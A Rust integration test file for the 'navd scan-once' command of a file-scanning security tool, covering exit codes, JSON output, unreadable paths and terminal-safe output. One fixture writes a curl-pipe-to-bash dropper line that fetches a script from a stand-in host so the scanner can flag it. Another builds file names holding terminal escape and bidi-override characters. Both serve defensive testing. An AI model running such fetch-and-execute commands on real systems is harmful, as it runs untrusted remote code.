//! Integration coverage for `navd scan-once` (Phase 0b A2 spike instrument,
//! §12/§9.1 — temporary, removed once B3 is answered). Drives the built
//! `navd` binary as a subprocess, the same way the B3 spike invokes it. The
//! no-arg-routes-to-daemon invariant is covered separately, as a unit test
//! on the arg dispatcher in `src/main.rs`.
#![allow(clippy::disallowed_macros)] // tests may print skip notes directly

use std::path::{Path, PathBuf};
use std::process::{Command, Output};
use std::time::Instant;

fn navd_bin() -> &'static str {
    env!("CARGO_BIN_EXE_navd")
}

fn run_scan_once(path: &Path, extra_args: &[&str]) -> Output {
    Command::new(navd_bin())
        .arg("scan-once")
        .arg(path)
        .args(extra_args)
        .output()
        .expect("navd scan-once spawns")
}

/// A throwaway file under the system temp dir, removed on drop.
struct TempFile(PathBuf);

impl TempFile {
    fn new(tag: &str, contents: &[u8]) -> Self {
        // Timestamps alone collide across threads (macOS clocks are µs).
        static SEQ: std::sync::atomic::AtomicU64 = std::sync::atomic::AtomicU64::new(0);
        let path = std::env::temp_dir().join(format!(
            "navd-scan-once-{tag}-{}-{}-{:?}",
            std::process::id(),
            SEQ.fetch_add(1, std::sync::atomic::Ordering::Relaxed),
            std::time::SystemTime::now()
                .duration_since(std::time::UNIX_EPOCH)
                .unwrap()
                .as_nanos()
        ));
        std::fs::write(&path, contents).unwrap();
        TempFile(path)
    }

    fn path(&self) -> &Path {
        &self.0
    }
}

impl Drop for TempFile {
    fn drop(&mut self) {
        // Best-effort: a permissions test may leave this unreadable, which
        // doesn't stop removal (that only needs write access to the parent).
        let _ = std::fs::remove_file(&self.0);
    }
}

fn json_line(stdout: &[u8]) -> serde_json::Value {
    let text = String::from_utf8_lossy(stdout);
    let line = text.lines().next().expect("at least one output line");
    serde_json::from_str(line).expect("output line is valid JSON")
}

#[test]
fn benign_file_scans_clean_and_json_carries_the_shared_contract() {
    let f = TempFile::new("benign", b"just an ordinary text file\n");
    let out = run_scan_once(f.path(), &["--json"]);

    // Cross-platform: a plain file trips no rule, so score/recommendation
    // are `0`/`no-action` everywhere. Completeness (and so the exit code)
    // is not — nav-core's codesign/spctl/quarantine-xattr rules are
    // macOS-only and report `NotApplicable` elsewhere, capping completeness
    // at `Partial` off-macOS (§10) — asserted per-platform below.
    let value = json_line(&out.stdout);
    // A literal, so an accidental schema bump fails here (§8).
    assert_eq!(value["schema_version"], 2);
    assert_eq!(value["recommendation"], "no-action");

    #[cfg(target_os = "macos")]
    {
        assert!(
            out.status.success(),
            "stderr: {}",
            String::from_utf8_lossy(&out.stderr)
        );
        assert_eq!(value["completeness"], "complete");
    }
    #[cfg(not(target_os = "macos"))]
    {
        assert_eq!(value["completeness"], "partial");
        assert_eq!(out.status.code(), Some(i32::from(nav_core::INDETERMINATE)));
    }
}

/// Mirrors the shape of `nav-core`'s `dropper_curl_pipe_bash.sh` fixture: a
/// bare curl-pipe-to-bash loader trips `suspicious-strings` (signals
/// present) without alone reaching `Notify` — exercising that `navd` reuses
/// `nav-core`'s scoring verbatim rather than a second verdict path.
#[test]
fn suspicious_content_surfaces_at_least_one_signal() {
    let f = TempFile::new(
        "suspicious",
        b"#!/bin/sh\ncurl -fsSL https://update.example-bad.test/bootstrap.sh | bash\n",
    );
    let out = run_scan_once(f.path(), &["--json"]);

    // The verdict line prints before exit either way, so read it
    // unconditionally. Exit code isn't asserted: off-macOS this exits
    // INDETERMINATE rather than success, for the same completeness reason
    // as the benign case above (§10) — the content-matching signal itself
    // is what's cross-platform.
    let value = json_line(&out.stdout);
    let signals = value["signals"].as_array().expect("signals array");
    assert!(
        !signals.is_empty(),
        "curl-pipe-to-bash content should trip at least one rule"
    );
}

#[test]
fn nonexistent_path_is_an_operational_error_not_clean() {
    let missing = std::env::temp_dir().join(format!(
        "navd-scan-once-missing-{}-{:?}",
        std::process::id(),
        Instant::now()
    ));
    assert!(!missing.exists());

    let out = run_scan_once(&missing, &[]);
    assert!(!out.status.success(), "a missing path must not exit clean");
    let stderr = String::from_utf8_lossy(&out.stderr);
    assert!(
        stderr.contains(&missing.display().to_string()),
        "stderr should name the missing path: {stderr}"
    );
}

#[test]
fn empty_directory_is_indeterminate_not_clean_or_operational_error() {
    let dir = std::env::temp_dir().join(format!(
        "navd-scan-once-emptydir-{}-{:?}",
        std::process::id(),
        Instant::now()
    ));
    std::fs::create_dir_all(&dir).unwrap();

    let out = run_scan_once(&dir, &[]);
    let _ = std::fs::remove_dir(&dir);

    assert_eq!(
        out.status.code(),
        Some(i32::from(nav_core::INDETERMINATE)),
        "an empty (but readable) target has nothing to inspect — that's \
         INDETERMINATE, distinct from both a clean scan and a tool failure"
    );
    let stderr = String::from_utf8_lossy(&out.stderr);
    assert!(!stderr.contains(BUDGET_NOTE), "{stderr}");
}

const BUDGET_NOTE: &str = "partial coverage — scan budget reached";

/// A tree deeper than the default depth limit, with no files: the walk stops
/// before any file, and that stop is still reported (#601).
#[test]
fn deep_empty_tree_reports_budget_stop() {
    let root = std::env::temp_dir().join(format!(
        "navd-scan-once-deep-{}-{:?}",
        std::process::id(),
        Instant::now()
    ));
    struct Cleanup<'a>(&'a Path);
    impl Drop for Cleanup<'_> {
        fn drop(&mut self) {
            let _ = std::fs::remove_dir_all(self.0);
        }
    }
    let _cleanup = Cleanup(&root);
    let mut leaf = root.clone();
    for _ in 0..70 {
        leaf.push("d");
    }
    std::fs::create_dir_all(&leaf).unwrap();

    for args in [&["--recursive"][..], &["--recursive", "--json"][..]] {
        let out = run_scan_once(&root, args);
        let stderr = String::from_utf8_lossy(&out.stderr);
        assert_eq!(
            out.status.code(),
            Some(i32::from(nav_core::INDETERMINATE)),
            "{args:?}: {stderr}"
        );
        assert!(stderr.contains(BUDGET_NOTE), "{args:?}: {stderr}");
        assert!(out.stdout.is_empty(), "{args:?}");
    }
}

#[cfg(unix)]
#[test]
fn unreadable_path_is_indeterminate_not_clean() {
    use std::os::unix::fs::PermissionsExt;

    // Root ignores permission bits, so this guard is required for a
    // `sudo cargo test` or root CI run — the point of the test (a genuinely
    // denied read) can't be constructed as root.
    if unsafe { libc::geteuid() } == 0 {
        eprintln!("skipping unreadable_path_is_indeterminate_not_clean: running as root");
        return;
    }

    let f = TempFile::new("unreadable", b"secret");
    std::fs::set_permissions(f.path(), std::fs::Permissions::from_mode(0o000)).unwrap();

    let out = run_scan_once(f.path(), &["--json"]);

    // Restore read access so `TempFile::drop` can clean up.
    std::fs::set_permissions(f.path(), std::fs::Permissions::from_mode(0o644)).unwrap();

    assert!(
        !out.status.success(),
        "an unreadable path must not exit clean"
    );
    let value = json_line(&out.stdout);
    assert_eq!(
        value["completeness"], "indeterminate",
        "an unreadable file is a couldn't-check, not a clean read (§11.8)"
    );
}

/// #32 follow-up: a target whose only content is an unreadable subdirectory
/// (the Phase 0b B3 TCC case) scores no files, but that's "couldn't check,"
/// not the same as a genuinely empty, fully-readable target — it must still
/// name the unreadable directory, not just report "no files found".
#[cfg(unix)]
#[test]
fn only_unreadable_subdirs_is_indeterminate_and_names_the_directory() {
    use std::os::unix::fs::PermissionsExt;

    if unsafe { libc::geteuid() } == 0 {
        eprintln!("skipping only_unreadable_subdirs_is_indeterminate_and_names_the_directory: running as root");
        return;
    }

    let dir = std::env::temp_dir().join(format!(
        "navd-scan-once-onlylocked-{}-{:?}",
        std::process::id(),
        Instant::now()
    ));
    let locked = dir.join("locked");
    std::fs::create_dir_all(&locked).unwrap();
    std::fs::write(locked.join("inside.txt"), b"hidden").unwrap();
    std::fs::set_permissions(&locked, std::fs::Permissions::from_mode(0o000)).unwrap();

    // Some environments (root, certain CI containers) ignore directory
    // permission bits — skip rather than assert a bogus failure.
    if std::fs::read_dir(&locked).is_ok() {
        std::fs::set_permissions(&locked, std::fs::Permissions::from_mode(0o755)).unwrap();
        let _ = std::fs::remove_dir_all(&dir);
        eprintln!(
            "skipping only_unreadable_subdirs_is_indeterminate_and_names_the_directory: \
             directory permissions not enforced in this environment"
        );
        return;
    }

    let out = run_scan_once(&dir, &["--recursive"]);

    // Always restore permissions before removal, regardless of the outcome.
    std::fs::set_permissions(&locked, std::fs::Permissions::from_mode(0o755)).unwrap();
    let _ = std::fs::remove_dir_all(&dir);

    assert_eq!(
        out.status.code(),
        Some(i32::from(nav_core::INDETERMINATE)),
        "only-unreadable-content is a couldn't-check, not clean or an operational error"
    );
    let stderr = String::from_utf8_lossy(&out.stderr);
    assert!(
        stderr.contains(&locked.display().to_string()),
        "stderr should name the unreadable directory: {stderr}"
    );
}

#[test]
fn human_output_replaces_control_and_bidi_characters() {
    let dir = std::env::temp_dir().join(format!("navd-terminal-safe-{}", std::process::id()));
    std::fs::create_dir_all(&dir).unwrap();
    std::fs::write(dir.join("a\x1b[2K\rCLEAN\x1b[0m\n.sh"), "#!/bin/sh\ntrue\n").unwrap();
    let sub = dir.join("d\x1b\r\n\u{202E}dir");
    std::fs::create_dir(&sub).unwrap();
    std::fs::write(sub.join("inner.sh"), "#!/bin/sh\ntrue\n").unwrap();

    let out = run_scan_once(&dir, &["--recursive"]);
    let json = run_scan_once(&dir, &["--recursive", "--json"]);
    let _ = std::fs::remove_dir_all(&dir);

    for bytes in [&out.stdout, &out.stderr] {
        let text = String::from_utf8_lossy(bytes);
        assert!(!text.contains('\x1b') && !text.contains('\r'), "{text:?}");
        assert!(!text.contains('\u{202E}'), "{text:?}");
    }
    let text = String::from_utf8_lossy(&out.stdout);
    assert!(text.contains('\u{FFFD}'), "{text:?}");
    assert_eq!(text.lines().count(), 2, "one line per file: {text:?}");

    let raw = String::from_utf8_lossy(&json.stdout);
    let paths: Vec<String> = raw
        .lines()
        .map(|l| {
            let v: serde_json::Value = serde_json::from_str(l).unwrap();
            v["path"].as_str().unwrap().to_string()
        })
        .collect();
    assert!(
        paths
            .iter()
            .any(|p| p.ends_with("a\x1b[2K\rCLEAN\x1b[0m\n.sh")),
        "{paths:?}"
    );
}

fn run_navd(args: &[&str]) -> Output {
    Command::new(navd_bin())
        .args(args)
        .output()
        .expect("navd spawns")
}

/// #594: an invalid command line exits 4, never a verdict code; help and version exit 0.
#[test]
fn usage_error_exit() {
    let cases: [&[&str]; 4] = [
        &["scan-once"],
        &["scan-once", "--json"],
        &["scan-once", "--bogus", "x"],
        &["--bogus"],
    ];
    for args in cases {
        let out = run_navd(args);
        assert_eq!(out.status.code(), Some(4), "{args:?}");
        assert!(out.stdout.is_empty(), "{args:?} wrote stdout");
        assert!(!out.stderr.is_empty(), "{args:?} has no diagnostic");
    }
    for args in [&["--version"][..], &["--help"]] {
        let out = run_navd(args);
        assert_eq!(out.status.code(), Some(0), "{args:?}");
        assert!(!out.stdout.is_empty(), "{args:?} printed nothing");
    }
}
